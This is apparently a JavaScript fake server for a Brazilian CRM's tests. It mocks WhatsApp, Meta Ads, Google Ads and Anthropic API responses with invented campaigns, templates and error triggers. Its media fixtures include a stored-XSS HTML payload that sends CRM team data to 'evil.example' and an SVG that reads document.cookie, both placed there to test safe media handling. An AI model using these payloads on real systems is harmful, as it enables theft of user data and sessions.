// Fake Meta Graph API for the tests: nothing ever reaches WhatsApp or Meta Ads.
// Logs each send to $FAKE_GRAPH_DIR/sent.jsonl. A phone ending in 99 gets a
// permanent error; the file $FAKE_GRAPH_DIR/ratelimit makes every send fail
// with Meta's spam rate-limit code.
//
// Anthropic Messages API (the CRM's AI assistant): POST /v1/messages answers
// with the requested sections; each request body is logged to
// $FAKE_GRAPH_DIR/ai.jsonl. The file $FAKE_GRAPH_DIR/ai-error makes it fail
// (500); a request mentioning RECUSE-ISTO gets a refusal.
//
// Meta Ads (the Intelligence's Marketing API reads): business "biz-test" has
// act_111 (two campaigns), act_222 (one) and act_999 (always fails). Numbers
// scale with the month asked (October = 10×, November = 11×) so a month's
// sync is recognizable; every other report (breakdowns, daily, ads) is empty.
// Each campaign's ad set says what it optimizes for (optimization_goal). Two
// more campaigns — followers (with Meta's own "results": followers) and brand
// awareness — deliver only in August 2026 (listed always, like a real
// account's campaigns and ad sets), for the reports that separate results by
// objective; no other month's numbers change.
//
// Google Ads (the Intelligence's Google Ads tab), under /gads: POST
// /gads/token trades the test-only refresh token for an access token; POST
// /gads/<version>/customers/<id>/googleAds:search answers by what the GAQL
// reads. Manager 9750000000 has 1111111111 (two campaigns, served one page
// at a time), 2222222222 (one) and 3333333333 (always USER_PERMISSION_DENIED);
// numbers scale with the month asked, like Meta's. Every search's headers go
// to $FAKE_GRAPH_DIR/gads.jsonl; the file $FAKE_GRAPH_DIR/gads-error makes
// every search fail as a Cloud project still at the Test access level.
// Google detalhado: every campaign's numbers also split by conversion action
// (60% "Formulário de contato", worth R$ 50 each on Search campaigns; 40%
// "Clique no WhatsApp"), device (70/25/5), region (80% São Paulo, 20%
// Paraná) and hour (40/35/25); Search campaigns report impression share; and
// campaign 1101 has ad groups, keywords, search terms and an ad.
import fs from "node:fs";
import http from "node:http";
import path from "node:path";

const DIR = process.env.FAKE_GRAPH_DIR ?? "/tmp/crm-fake-graph";
const PORT = Number(process.env.FAKE_GRAPH_PORT ?? 3199);
fs.mkdirSync(DIR, { recursive: true });
let n = 0;

const CONVERSATION = "onsite_conversion.messaging_conversation_started_7d";
/** Lead novo de cliente: { act_111: { conversations, leads, leadCampaign? }, gads_1111111111: conversions } — written by the test. */
const todayLeads = () => {
  try {
    return JSON.parse(fs.readFileSync(path.join(DIR, "today-leads.json"), "utf8"));
  } catch {
    return {};
  }
};
const AD_ACCOUNTS = [
  { id: "act_111", name: "Ribeiro Odonto - Meta", account_status: 1 },
  { id: "act_222", name: "Clínica Sol - Meta", account_status: 1 },
  { id: "act_999", name: "Conta com erro", account_status: 1 },
];
const CAMPAIGNS = {
  act_111: [
    { id: "cmp-11", name: "Mensagens Odonto", objective: "OUTCOME_ENGAGEMENT", goal: "CONVERSATIONS", status: "ACTIVE", spend: 100, extra: 0.5, impressions: 10000, clicks: 200, link: 150, reach: 4000, conversations: 12 },
    { id: "cmp-12", name: "Tráfego site", objective: "OUTCOME_TRAFFIC", goal: "LINK_CLICKS", status: "PAUSED", spend: 50, extra: 0, impressions: 5000, clicks: 100, link: 80, reach: 2000, conversations: null },
  ],
  act_222: [{ id: "cmp-21", name: "Cadastros Sol", objective: "OUTCOME_LEADS", goal: "LEAD_GENERATION", status: "ACTIVE", spend: 30, extra: 0, impressions: 3000, clicks: 60, link: 40, reach: 1000, conversations: 3 }],
};
const OBJECTIVE_CAMPAIGNS = {
  act_111: [
    { id: "cmp-13", name: "Seguidores Instagram", objective: "OUTCOME_ENGAGEMENT", goal: "PROFILE_AND_PAGE_ENGAGEMENT", status: "ACTIVE", spend: 20, extra: 0, impressions: 6000, clicks: 90, link: 0, reach: 3000, conversations: null, followers: 40 },
  ],
  act_222: [
    { id: "cmp-22", name: "Reconhecimento Sol", objective: "OUTCOME_AWARENESS", goal: "REACH", status: "ACTIVE", spend: 10, extra: 0, impressions: 20000, clicks: 30, link: 10, reach: 8000, conversations: null },
  ],
};
const campaignsOf = (node) => [...(CAMPAIGNS[node] ?? []), ...(OBJECTIVE_CAMPAIGNS[node] ?? [])];
const ACCOUNT_REACH = { act_111: 5000, act_222: 1200 };

/** GET /v21.0/... of the Marketing API, or null when it isn't one. */
function metaAds(url) {
  const m = url.pathname.match(/^\/v\d+\.\d+\/([^/]+)(?:\/([a-z_]+))?$/);
  if (!m) return null;
  const [, node, edge] = m;
  const q = url.searchParams;
  if (node === "biz-test" && !edge) return [200, { owned_ad_accounts: { data: AD_ACCOUNTS }, client_ad_accounts: { data: [] } }];
  if (!node.startsWith("act_")) return null;
  if (node === "act_999") return [400, { error: { message: "fake: account unavailable", code: 100 } }];
  const camps = campaignsOf(node);
  if (edge === "campaigns") return [200, { data: camps.map((c) => ({ id: c.id, objective: c.objective, effective_status: c.status })) }];
  if (edge === "adsets") {
    return [200, { data: camps.map((c) => ({ id: `as-${c.id}`, campaign_id: c.id, optimization_goal: c.goal, name: `Conjunto ${c.name}`, effective_status: c.status })) }];
  }
  if (edge !== "insights") return [200, { data: [] }];
  const range = JSON.parse(q.get("time_range") ?? "null");
  const f = range ? Number(range.since.slice(5, 7)) : 1;
  const plain = !q.get("breakdowns") && !q.get("time_increment") && !q.get("filtering");
  // Lead novo de cliente: today's contacts per campaign, from today-leads.json (the test writes it):
  // { conversations, leads } in a message campaign, and `leadCampaign` = the result of a lead campaign
  // that counts a site contact (no "lead" action — only Meta's own "Resultados").
  // (One whole day — the closing of yesterday — reads the same file.)
  const oneDay = q.get("date_preset") === "today" || (range && range.since === range.until);
  if (q.get("level") === "campaign" && oneDay && (q.get("fields") ?? "").startsWith("campaign_id,objective,actions")) {
    // Which day was asked: the test checks it is Brasília's date, never the account's own "today".
    fs.appendFileSync(path.join(DIR, "today-days.jsonl"), JSON.stringify({ src: "meta", node, day: range ? range.since : q.get("date_preset") }) + "\n");
    const today = todayLeads()[node];
    if (!today) return [200, { data: [] }];
    const withResults = (q.get("fields") ?? "").includes("results");
    const rows = [
      {
        campaign_id: "today-msg",
        objective: "OUTCOME_ENGAGEMENT",
        actions: [{ action_type: CONVERSATION, value: String(today.conversations ?? 0) }, { action_type: "lead", value: String(today.leads ?? 0) }],
        ...(withResults ? { results: [{ indicator: `actions:${CONVERSATION}`, values: [{ value: String(today.conversations ?? 0) }] }] } : {}),
      },
    ];
    if (today.leadCampaign) {
      rows.push({
        campaign_id: "today-lead",
        objective: "OUTCOME_LEADS",
        actions: [{ action_type: "link_click", value: String(today.leadCampaign * 4) }],
        ...(withResults ? { results: [{ indicator: "actions:offsite_conversion.fb_pixel_custom", values: [{ value: String(today.leadCampaign) }] }] } : {}),
      });
    }
    return [200, { data: rows }];
  }
  if (q.get("level") === "campaign" && plain) {
    const delivering = range?.since?.startsWith("2026-08") ? camps : (CAMPAIGNS[node] ?? []);
    const september = Boolean(range?.since?.startsWith("2026-09"));
    return [
      200,
      {
        data: delivering.map((c) => ({
          campaign_id: c.id,
          campaign_name: c.name,
          spend: String(c.spend * f + c.extra),
          impressions: String(c.impressions * f),
          clicks: String(c.clicks * f),
          inline_link_clicks: String(c.link * f),
          reach: String(c.reach * f),
          actions: [
            ...(c.conversations === null ? [] : [{ action_type: CONVERSATION, value: String(c.conversations * f) }]),
            // Formulários preenchidos (dez/2026): in September the lead campaign also has Meta's "lead" action (5)
            // and its own "Resultados" — 9 forms counted by a custom conversion of the site, the number that counts.
            ...(c.id === "cmp-21" && september ? [{ action_type: "lead", value: "5" }] : []),
          ],
          // Meta's own "Resultados" (the followers campaign, and the lead campaign in September).
          ...(c.followers ? { results: [{ indicator: "actions:instagram_profile_follow", values: [{ value: String(c.followers * f) }] }] } : {}),
          ...(c.id === "cmp-21" && september ? { results: [{ indicator: "actions:offsite_conversion.custom.555", values: [{ value: "9" }] }] } : {}),
        })),
      },
    ];
  }
  if (q.get("level") === "account" && plain && q.get("fields") === "reach") return [200, { data: [{ reach: String((ACCOUNT_REACH[node] ?? 0) * f) }] }];
  return [200, { data: [] }];
}

const TEMPLATES = [
  {
    name: "promo_novembro",
    language: "pt_BR",
    status: "APPROVED",
    category: "MARKETING",
    components: [{ type: "BODY", text: "Olá {{1}}! A {{2}} tem uma condição especial em novembro. Responda SIM para saber mais ou SAIR para não receber." }],
  },
  { name: "boas_vindas", language: "pt_BR", status: "APPROVED", category: "UTILITY", components: [{ type: "BODY", text: "Oi! Obrigado pelo contato." }] },
  { name: "pendente", language: "pt_BR", status: "PENDING", category: "MARKETING", components: [] },
  // Prospecção fria: an image on top (the per-contact "Estudo exclusivo") and the unsubscribe button.
  {
    name: "prospeccao_estudo_img",
    language: "pt_BR",
    status: "APPROVED",
    category: "MARKETING",
    components: [
      { type: "HEADER", format: "IMAGE", example: { header_handle: ["https://example.invalid/sample.png"] } },
      { type: "BODY", text: "Olá, tudo bem? Aqui é {{1}}, da Legado Enterprise. Preparamos um estudo rápido sobre o potencial da sua empresa para 2027." },
      { type: "FOOTER", text: "Legado Enterprise" },
      {
        type: "BUTTONS",
        buttons: [
          { type: "QUICK_REPLY", text: "Quero entender" },
          { type: "QUICK_REPLY", text: "Agora não" },
          { type: "QUICK_REPLY", text: "Não quero receber" },
        ],
      },
    ],
  },
  // The one Meta approved for Vitor (dez/2026): "Quero receber" / "Não quero".
  {
    name: "prospeccao_15_12_imagem",
    language: "pt_BR",
    status: "APPROVED",
    category: "MARKETING",
    components: [
      { type: "HEADER", format: "IMAGE", example: { header_handle: ["https://example.invalid/sample.png"] } },
      { type: "BODY", text: "Olá, {{1}}! Aqui é o Vitor, da Legado Enterprise, empresa especializada em tráfego pago. Posso te enviar?" },
      { type: "FOOTER", text: "Legado Enterprise" },
      { type: "BUTTONS", buttons: [{ type: "QUICK_REPLY", text: "Quero receber" }, { type: "QUICK_REPLY", text: "Não quero" }] },
    ],
  },
  // Its plain-text sibling (Teste A/B against the one with the image).
  {
    name: "prospeccao_15_12_sem_imag",
    language: "pt_BR",
    status: "APPROVED",
    category: "MARKETING",
    components: [
      { type: "BODY", text: "Olá, {{1}}! Uma pergunta direta: sua empresa já investe em tráfego pago? Posso te mandar um estudo rápido?" },
      { type: "FOOTER", text: "Legado Enterprise" },
      { type: "BUTTONS", buttons: [{ type: "QUICK_REPLY", text: "Quero receber" }, { type: "QUICK_REPLY", text: "Não quero" }] },
    ],
  },
  { name: "video_topo", language: "pt_BR", status: "APPROVED", category: "MARKETING", components: [{ type: "HEADER", format: "VIDEO" }, { type: "BODY", text: "Veja o vídeo." }] },
];

// WhatsApp media a lead "sent" (GET /vX/<id> → its URL and type, then the bytes):
// a photo, and files whose type would run scripts if a browser rendered them.
const MEDIA = {
  "media-jpg": { mime: "image/jpeg", body: Buffer.from([0xff, 0xd8, 0xff, 0xe0, 0, 16, 0x4a, 0x46, 0x49, 0x46]) },
  "media-html": { mime: "text/html", body: Buffer.from("<script>fetch('/api/crm/team/').then(r=>r.text()).then(t=>fetch('https://evil.example/?'+t))</script>") },
  "media-svg": { mime: "image/svg+xml", body: Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.cookie)</script></svg>') },
};

const GADS_MANAGER = "9750000000";
const GADS_ACCOUNTS = [
  { id: "1111111111", name: "Alta Tensão Solar - Google" },
  { id: "2222222222", name: "Clínica Sol - Google" },
  { id: "3333333333", name: "Conta Google sem acesso" },
];
const GADS_CAMPAIGNS = {
  1111111111: [
    { id: "1101", name: "Pesquisa Energia Solar", status: "ENABLED", channel: "SEARCH", cost: 120.5, impressions: 8000, clicks: 400, conversions: 20 },
    { id: "1102", name: "Performance Max Solar", status: "PAUSED", channel: "PERFORMANCE_MAX", cost: 80, impressions: 12000, clicks: 150, conversions: 5.5 },
  ],
  2222222222: [{ id: "2201", name: "Pesquisa Clínica", status: "ENABLED", channel: "SEARCH", cost: 40, impressions: 2000, clicks: 90, conversions: 3 }],
};
const GADS_ACTIONS = [
  { name: "Formulário de contato", category: "SUBMIT_LEAD_FORM", share: 0.6, valueEach: 50 },
  { name: "Clique no WhatsApp", category: "CONTACT", share: 0.4, valueEach: 0 },
];
const GADS_DEVICES = [
  ["MOBILE", 0.7],
  ["DESKTOP", 0.25],
  ["TABLET", 0.05],
];
const GADS_REGIONS = [
  ["geoTargetConstants/20106", 0.8],
  ["geoTargetConstants/20103", 0.2],
];
const GADS_REGION_NAMES = { "geoTargetConstants/20106": "São Paulo", "geoTargetConstants/20103": "Paraná" };
const GADS_HOURS = [
  ["MONDAY", 10, 0.4],
  ["WEDNESDAY", 14, 0.35],
  ["SATURDAY", 20, 0.25],
];
// Campaign 1101's insides: [name, share of the campaign] per ad group, keyword, search term.
const GADS_AD_GROUPS = [
  ["501", "Energia solar residencial", 0.7],
  ["502", "Energia solar empresas", 0.3],
];
const GADS_KEYWORDS = [
  ["energia solar", "BROAD", 8, "Energia solar residencial", 0.5],
  ["placa solar preço", "PHRASE", 6, "Energia solar residencial", 0.2],
  ["instalação painel solar", "EXACT", null, "Energia solar empresas", 0.3],
];
const GADS_SEARCH_TERMS = [
  ["energia solar sorocaba", "ADDED", "Energia solar residencial", 0.45],
  ["quanto custa placa solar", "NONE", "Energia solar residencial", 0.35],
  ["curso energia solar", "EXCLUDED", "Energia solar empresas", 0.2],
];

const gadsFailure = (code, kind, value, message) => [
  code,
  {
    error: {
      code,
      message: "The caller does not have permission",
      status: "PERMISSION_DENIED",
      details: [{ "@type": "type.googleapis.com/google.ads.googleads.v26.errors.GoogleAdsFailure", errors: [{ errorCode: { [kind]: value }, message }] }],
    },
  },
];

/** The fake Google Ads API (OAuth token + GAQL search), or null when the request isn't for it. */
function googleAds(req, body) {
  const url = new URL(req.url, "http://localhost");
  if (!url.pathname.startsWith("/gads/")) return null;
  if (req.method === "POST" && url.pathname === "/gads/token") {
    const p = new URLSearchParams(body);
    const valid = p.get("grant_type") === "refresh_token" && p.get("refresh_token") === "test-only-refresh-token" && p.get("client_secret") === "test-only-client-secret";
    return valid ? [200, { access_token: "fake-google-access", expires_in: 3599, token_type: "Bearer" }] : [400, { error: "invalid_grant" }];
  }
  const m = url.pathname.match(/^\/gads\/(v\d+)\/customers\/(\d+)\/googleAds:search$/);
  if (req.method !== "POST" || !m) return [404, { error: { code: 404, message: "fake: not found" } }];
  const [, version, customer] = m;
  const b = JSON.parse(body || "{}");
  const q = String(b.query ?? "");
  fs.appendFileSync(
    path.join(DIR, "gads.jsonl"),
    JSON.stringify({ version, customer, developerToken: req.headers["developer-token"] ?? null, loginCustomerId: req.headers["login-customer-id"] ?? null, auth: req.headers.authorization ?? null, query: q, pageToken: b.pageToken ?? null }) + "\n"
  );
  if (req.headers.authorization !== "Bearer fake-google-access") return [401, { error: { code: 401, message: "fake: bad access token", status: "UNAUTHENTICATED" } }];
  if (fs.existsSync(path.join(DIR, "gads-error"))) {
    return gadsFailure(403, "authorizationError", "CLOUD_PROJECT_NOT_APPROVED_FOR_PRODUCTION", "The Google Cloud project is not approved for production access.");
  }
  if (/FROM customer_client\b/.test(q)) {
    if (customer !== GADS_MANAGER) return gadsFailure(403, "authorizationError", "USER_PERMISSION_DENIED", "fake: not the manager account");
    return [200, { results: GADS_ACCOUNTS.map((a) => ({ customerClient: { id: a.id, descriptiveName: a.name, currencyCode: "BRL" } })) }];
  }
  if (customer === "3333333333") return gadsFailure(403, "authorizationError", "USER_PERMISSION_DENIED", "fake: no access to this customer");
  const range = q.match(/BETWEEN '(\d{4}-\d{2}-\d{2})' AND '(\d{4}-\d{2}-\d{2})'/);
  const f = range ? Number(range[1].slice(5, 7)) : 1;
  const valueOf = (c) => (c.channel === "SEARCH" ? c.conversions * GADS_ACTIONS[0].share * GADS_ACTIONS[0].valueEach : 0);
  const metrics = (c, share = 1) => ({
    costMicros: String(Math.round(c.cost * f * share * 1e6)),
    impressions: String(Math.round(c.impressions * f * share)),
    clicks: String(Math.round(c.clicks * f * share)),
    conversions: c.conversions * f * share,
    conversionsValue: (valueOf(c) ?? 0) * f * share,
  });
  const camps = GADS_CAMPAIGNS[customer] ?? [];
  const campaignOf = (c) => ({ id: c.id, name: c.name });
  const only = (rows) => {
    const id = (q.match(/campaign\.id = (\d+)/) ?? [])[1];
    return id ? rows.filter((c) => c.id === id) : rows;
  };
  if (/segments\.conversion_action_name/.test(q)) {
    return [
      200,
      {
        results: camps.flatMap((c) =>
          GADS_ACTIONS.map((a) => ({
            campaign: campaignOf(c),
            segments: { conversionActionName: a.name, conversionActionCategory: a.category },
            metrics: { conversions: c.conversions * f * a.share, conversionsValue: c.channel === "SEARCH" ? c.conversions * f * a.share * a.valueEach : 0 },
          }))
        ),
      },
    ];
  }
  if (/metrics\.search_impression_share/.test(q)) {
    const search = camps.filter((c) => c.channel === "SEARCH");
    return [200, { results: search.map((c) => ({ campaign: campaignOf(c), metrics: { searchImpressionShare: 0.62, searchBudgetLostImpressionShare: 0.18, searchRankLostImpressionShare: 0.2 } })) }];
  }
  if (/segments\.device/.test(q)) {
    return [200, { results: camps.flatMap((c) => GADS_DEVICES.map(([device, share]) => ({ campaign: campaignOf(c), segments: { device }, metrics: metrics(c, share) }))) }];
  }
  if (/FROM geographic_view\b/.test(q)) {
    return [200, { results: camps.flatMap((c) => GADS_REGIONS.map(([geoTargetRegion, share]) => ({ campaign: campaignOf(c), segments: { geoTargetRegion }, metrics: metrics(c, share) }))) }];
  }
  if (/FROM geo_target_constant\b/.test(q)) {
    const wanted = [...q.matchAll(/'(geoTargetConstants\/\d+)'/g)].map((m) => m[1]);
    return [200, { results: wanted.filter((r) => GADS_REGION_NAMES[r]).map((r) => ({ geoTargetConstant: { resourceName: r, name: GADS_REGION_NAMES[r] } })) }];
  }
  if (/segments\.hour/.test(q)) {
    return [
      200,
      { results: camps.flatMap((c) => GADS_HOURS.map(([dayOfWeek, hour, share]) => ({ campaign: campaignOf(c), segments: { dayOfWeek, hour }, metrics: metrics(c, share) }))) },
    ];
  }
  // Campaign 1101 is the only one with ad groups, keywords, search terms and ads.
  const inside = only(camps).filter((c) => c.id === "1101");
  if (/FROM ad_group\b/.test(q)) {
    return [200, { results: inside.flatMap((c) => GADS_AD_GROUPS.map(([id, name, share]) => ({ campaign: campaignOf(c), adGroup: { id, name, status: "ENABLED" }, metrics: metrics(c, share) }))) }];
  }
  if (/FROM keyword_view\b/.test(q)) {
    return [
      200,
      {
        results: inside.flatMap((c) =>
          GADS_KEYWORDS.map(([text, matchType, qualityScore, adGroup, share]) => ({
            campaign: campaignOf(c),
            adGroup: { name: adGroup },
            adGroupCriterion: { keyword: { text, matchType }, ...(qualityScore === null ? {} : { qualityInfo: { qualityScore } }) },
            metrics: metrics(c, share),
          }))
        ),
      },
    ];
  }
  if (/FROM search_term_view\b/.test(q)) {
    return [
      200,
      {
        results: inside.flatMap((c) =>
          GADS_SEARCH_TERMS.map(([searchTerm, status, adGroup, share]) => ({ campaign: campaignOf(c), adGroup: { name: adGroup }, searchTermView: { searchTerm, status }, metrics: metrics(c, share) }))
        ),
      },
    ];
  }
  if (/FROM ad_group_ad\b/.test(q)) {
    return [
      200,
      {
        results: inside.map((c) => ({
          campaign: campaignOf(c),
          adGroup: { name: "Energia solar residencial" },
          adGroupAd: {
            status: "ENABLED",
            ad: {
              id: "9001",
              type: "RESPONSIVE_SEARCH_AD",
              finalUrls: ["https://altatensaosolar.example/orcamento"],
              responsiveSearchAd: {
                headlines: [{ text: "Energia Solar em Sorocaba" }, { text: "Economize até 95% na Conta" }, { text: "Orçamento Grátis" }],
                descriptions: [{ text: "Instalação completa com garantia. Fale com um especialista." }],
              },
            },
          },
          metrics: metrics(c),
        })),
      },
    ];
  }
  if (/FROM campaign\b/.test(q)) {
    const rows = camps.map((c) => ({ campaign: { resourceName: `customers/${customer}/campaigns/${c.id}`, id: c.id, name: c.name, status: c.status, advertisingChannelType: c.channel }, metrics: metrics(c) }));
    if (rows.length > 1) return b.pageToken === "p2" ? [200, { results: rows.slice(1) }] : [200, { results: rows.slice(0, 1), nextPageToken: "p2" }];
    return [200, { results: rows }];
  }
  if (/FROM customer\b/.test(q) && (/DURING TODAY/.test(q) || /segments\.date = '\d{4}-\d{2}-\d{2}'/.test(q))) {
    fs.appendFileSync(path.join(DIR, "today-days.jsonl"), JSON.stringify({ src: "google", customer, day: q.match(/segments\.date = '([\d-]+)'/)?.[1] ?? "TODAY" }) + "\n");
    const today = todayLeads()[`gads_${customer}`];
    return [200, { results: today === undefined ? [] : [{ customer: { timeZone: "America/Sao_Paulo" }, metrics: { conversions: today } }] }];
  }
  if (/FROM customer\b/.test(q) && range) {
    // The account's whole period, split evenly between its first and last day.
    const total = camps.reduce((t, c) => ({ cost: t.cost + c.cost, impressions: t.impressions + c.impressions, clicks: t.clicks + c.clicks, conversions: t.conversions + c.conversions }), { cost: 0, impressions: 0, clicks: 0, conversions: 0 });
    const days = range[1] === range[2] ? [range[1]] : [range[1], range[2]];
    return [200, { results: days.map((date) => ({ segments: { date }, metrics: metrics(total, 1 / days.length) })) }];
  }
  return [200, { results: [] }];
}

// Images the CRM uploads to WhatsApp (POST /<phone>/media): kept in memory, served back like the lead's media.
const UPLOADS = new Map();
function splitMultipart(buf, boundary) {
  const sep = Buffer.from(`--${boundary}`);
  const parts = [];
  let start = buf.indexOf(sep);
  while (start !== -1) {
    const next = buf.indexOf(sep, start + sep.length);
    if (next === -1) break;
    const part = buf.subarray(start + sep.length + 2, next - 2);
    const headEnd = part.indexOf("\r\n\r\n");
    if (headEnd !== -1) parts.push({ headers: part.subarray(0, headEnd).toString(), data: part.subarray(headEnd + 4) });
    start = next;
  }
  return parts;
}

http
  .createServer((req, res) => {
    const chunks = [];
    let body = "";
    req.on("data", (c) => chunks.push(c));
    req.on("end", () => {
      const raw = Buffer.concat(chunks);
      body = raw.toString();
      const json = (code, obj) => {
        res.writeHead(code, { "Content-Type": "application/json" });
        res.end(JSON.stringify(obj));
      };
      if (req.method === "POST" && req.url.startsWith("/v1/messages")) {
        const b = JSON.parse(body || "{}");
        fs.appendFileSync(path.join(DIR, "ai.jsonl"), JSON.stringify({ headers: { beta: req.headers["anthropic-beta"] ?? null, auth: req.headers["x-api-key"] ?? req.headers.authorization ?? null }, body: b }) + "\n");
        if (fs.existsSync(path.join(DIR, "ai-error"))) return json(500, { type: "error", error: { type: "api_error", message: "fake: overloaded" } });
        const prompt = String(b.messages?.[0]?.content ?? "");
        const refused = prompt.includes("RECUSE-ISTO");
        const sections = [...prompt.matchAll(/## ([^,.]+?)(?=,|\.| \(|$)/g)].map((m) => m[1].trim());
        const name = (prompt.match(/"analise":"([^"]+)"/) ?? [])[1] ?? "análise";
        const text = sections.map((t) => `## ${t}\n- Leitura de teste para ${name}.`).join("\n\n");
        return json(200, {
          id: `msg_fake_${++n}`,
          type: "message",
          role: "assistant",
          model: b.model,
          content: refused ? [] : [{ type: "text", text }],
          stop_reason: refused ? "refusal" : "end_turn",
          stop_details: refused ? { type: "refusal", category: null, explanation: "fake refusal" } : null,
          stop_sequence: null,
          usage: { input_tokens: Math.ceil(prompt.length / 4), output_tokens: Math.ceil(text.length / 4) },
        });
      }
      const gads = googleAds(req, body);
      if (gads) return json(...gads);
      if (req.method === "POST" && /\/media$/.test(req.url)) {
        const boundary = ((req.headers["content-type"] ?? "").match(/boundary=(.+)$/) ?? [])[1];
        const parts = boundary ? splitMultipart(raw, boundary) : [];
        const type = parts.find((p) => /name="type"/.test(p.headers))?.data.toString() ?? "";
        const file = parts.find((p) => /name="file"/.test(p.headers));
        if (!file) return json(400, { error: { message: "no file", code: 100 } });
        if (fs.existsSync(path.join(DIR, "media-error"))) return json(400, { error: { message: "Upload failed", code: 131053, error_data: { details: "Falha no envio da mídia" } } });
        const id = `upl-${++n}`;
        UPLOADS.set(id, { mime: type, body: Buffer.from(file.data) });
        fs.appendFileSync(path.join(DIR, "uploads.jsonl"), JSON.stringify({ id, type, filename: (file.headers.match(/filename="([^"]*)"/) ?? [])[1], bytes: file.data.length }) + "\n");
        // The bytes too, for the tests that check what went to Meta (the voice message's Ogg file).
        fs.writeFileSync(path.join(DIR, `${id}.bin`), file.data);
        return json(200, { id });
      }
      const mediaMeta = req.method === "GET" && req.url.match(/^\/v\d+\.\d+\/(media-[a-z]+|upl-\d+)$/);
      const known = mediaMeta && (MEDIA[mediaMeta[1]] ?? UPLOADS.get(mediaMeta[1]));
      if (known) return json(200, { url: `http://localhost:${PORT}/media-file/${mediaMeta[1]}`, mime_type: known.mime });
      const mediaFile = req.method === "GET" && req.url.match(/^\/media-file\/(media-[a-z]+|upl-\d+)$/);
      const served = mediaFile && (MEDIA[mediaFile[1]] ?? UPLOADS.get(mediaFile[1]));
      if (served) {
        res.writeHead(200, { "Content-Type": served.mime });
        return res.end(served.body);
      }
      if (req.method === "GET" && req.url.includes("message_templates")) return json(200, { data: TEMPLATES });
      if (req.method === "GET") {
        const ads = metaAds(new URL(req.url, "http://localhost"));
        if (ads) return json(...ads);
      }
      if (req.method === "POST" && req.url.endsWith("/messages")) {
        const b = JSON.parse(body || "{}");
        // Blue ticks / "digitando…": not a message.
        if (b.status === "read") {
          fs.appendFileSync(path.join(DIR, "reads.jsonl"), JSON.stringify({ messageId: b.message_id, typing: b.typing_indicator?.type ?? null }) + "\n");
          if (fs.existsSync(path.join(DIR, "read-error"))) return json(400, { error: { message: "Invalid message id", code: 131009 } });
          return json(200, { success: true });
        }
        const id = `wamid.fake.${Date.now()}.${++n}`;
        const media = b.image ?? b.video ?? b.audio ?? b.document;
        const entry = {
          id,
          to: b.to,
          type: b.type,
          template: b.template?.name,
          params: b.template?.components?.find((c) => c.type === "body")?.parameters?.map((p) => p.text) ?? [],
          headerImage: b.template?.components?.find((c) => c.type === "header")?.parameters?.[0]?.image?.link,
          headerImageId: b.template?.components?.find((c) => c.type === "header")?.parameters?.[0]?.image?.id,
          text: b.text?.body,
          context: b.context?.message_id,
          mediaId: media?.id,
          caption: media?.caption,
          filename: media?.filename,
          voice: media?.voice,
          reaction: b.reaction,
        };
        fs.appendFileSync(path.join(DIR, "sent.jsonl"), JSON.stringify(entry) + "\n");
        if (fs.existsSync(path.join(DIR, "ratelimit"))) return json(400, { error: { message: "spam rate limit hit", code: 131048 } });
        // An older Graph version that doesn't know the voice-message flag.
        if (media?.voice && fs.existsSync(path.join(DIR, "voice-error"))) return json(400, { error: { message: "(#100) Param audio[voice] is not valid", code: 100 } });
        if (String(b.to).endsWith("99")) {
          return json(400, { error: { message: "Recipient phone number not on WhatsApp", code: 131026, error_data: { details: "Número sem WhatsApp" } } });
        }
        return json(200, { messages: [{ id }] });
      }
      json(404, { error: { message: "not found" } });
    });
  })
  .listen(PORT, () => console.log(`fake graph on ${PORT}`));
